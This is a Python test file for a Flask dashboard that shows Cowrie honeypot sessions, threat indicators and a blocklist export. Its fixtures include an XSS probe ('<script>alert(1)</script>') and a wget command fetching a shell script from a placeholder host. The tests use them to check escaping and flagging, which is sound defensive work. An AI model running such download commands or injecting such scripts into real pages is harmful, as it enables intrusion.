import json
import os
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "web"))
from app import app


class WebTest(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        app.config["DB"] = os.path.join(self.folder.name, "test.db")
        db = sqlite3.connect(app.config["DB"])
        db.execute("CREATE TABLE sessions(session_id TEXT, src_ip TEXT, started_at TEXT)")
        db.execute("CREATE TABLE events(id INTEGER PRIMARY KEY, session_id TEXT,"
                   " timestamp TEXT, raw_json TEXT)")
        db.execute("INSERT INTO sessions VALUES('s1','203.0.113.5','2026-12-25T10:00:00Z')")
        event = {"eventid": "cowrie.command.input", "input": "<script>alert(1)</script>",
                 "timestamp": "2026-12-25T10:00:00.000000Z"}
        db.execute("INSERT INTO events(session_id,timestamp,raw_json) VALUES('s1',?,?)",
                   (event["timestamp"], json.dumps(event)))
        db.commit()
        db.close()
        self.client = app.test_client()

    def tearDown(self):
        self.folder.cleanup()

    def test_session_list(self):
        self.assertIn(b"203.0.113.5", self.client.get("/").data)

    def test_attacker_input_is_escaped(self):
        page = self.client.get("/session/s1").data
        self.assertIn(b"&lt;script&gt;", page)
        self.assertNotIn(b"<script>alert", page)

    def test_command_is_flagged_and_sidebar_shows_verdict(self):
        db = sqlite3.connect(app.config["DB"])
        event = {"eventid": "cowrie.command.input", "input": "wget http://example.com/a.sh",
                 "timestamp": "2026-12-25T10:00:01.000000Z"}
        db.execute("INSERT INTO events(session_id,timestamp,raw_json) VALUES('s1',?,?)",
                   (event["timestamp"], json.dumps(event)))
        db.execute("CREATE TABLE indicators(indicator TEXT, type TEXT, source TEXT,"
                   " tags TEXT, verdict TEXT)")
        db.execute("INSERT INTO indicators VALUES('http://example.com/a.sh','url',"
                   "'virustotal','detections=0/91','clean')")
        db.commit()
        db.close()
        page = self.client.get("/session/s1").data
        self.assertIn(b'class="event flagged"', page)
        self.assertIn(b"detections=0/91", page)

    def test_ioc_table_and_csv_export_only_malicious(self):
        db = sqlite3.connect(app.config["DB"])
        db.execute("CREATE TABLE session_indicators(session_id TEXT, type TEXT, indicator TEXT)")
        db.execute("CREATE TABLE indicators(indicator TEXT, type TEXT, source TEXT,"
                   " score INTEGER, tags TEXT, verdict TEXT, last_seen TEXT)")
        for value, verdict in (("bad-hash", "malicious"), ("good-hash", "clean")):
            db.execute("INSERT INTO session_indicators VALUES('s1','hash',?)", (value,))
            db.execute("INSERT INTO indicators VALUES(?,'hash','virustotal',0,'',?,'now')",
                       (value, verdict))
        db.commit()
        db.close()
        self.assertIn(b"good-hash", self.client.get("/iocs").data)
        self.assertNotIn(b"good-hash", self.client.get("/iocs?verdict=malicious").data)
        export = self.client.get("/blocklist.csv").data
        self.assertIn(b"bad-hash", export)
        self.assertNotIn(b"good-hash", export)

    def test_dashboard_counts_sessions(self):
        page = self.client.get("/dashboard").data
        self.assertIn(b"<b>1</b> Sessions", page)
        self.assertIn(b"2026-12-25 10:00", page)

    def test_samples_show_on_map_but_not_in_blocklist(self):
        sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "sample"))
        from load_samples import load
        load(app.config["DB"].replace("test.db", "demo.db"))
        app.config["DB"] = app.config["DB"].replace("test.db", "demo.db")
        load(app.config["DB"])
        page = self.client.get("/dashboard").data
        self.assertIn(b"<b>3</b> Sessions", page)
        self.assertIn(b"192.0.2.10", page)
        export = self.client.get("/blocklist.csv").data
        self.assertEqual(len(export.strip().splitlines()), 1)  # header only

    def test_unknown_session(self):
        self.assertEqual(self.client.get("/session/nope").status_code, 404)


if __name__ == "__main__":
    unittest.main()
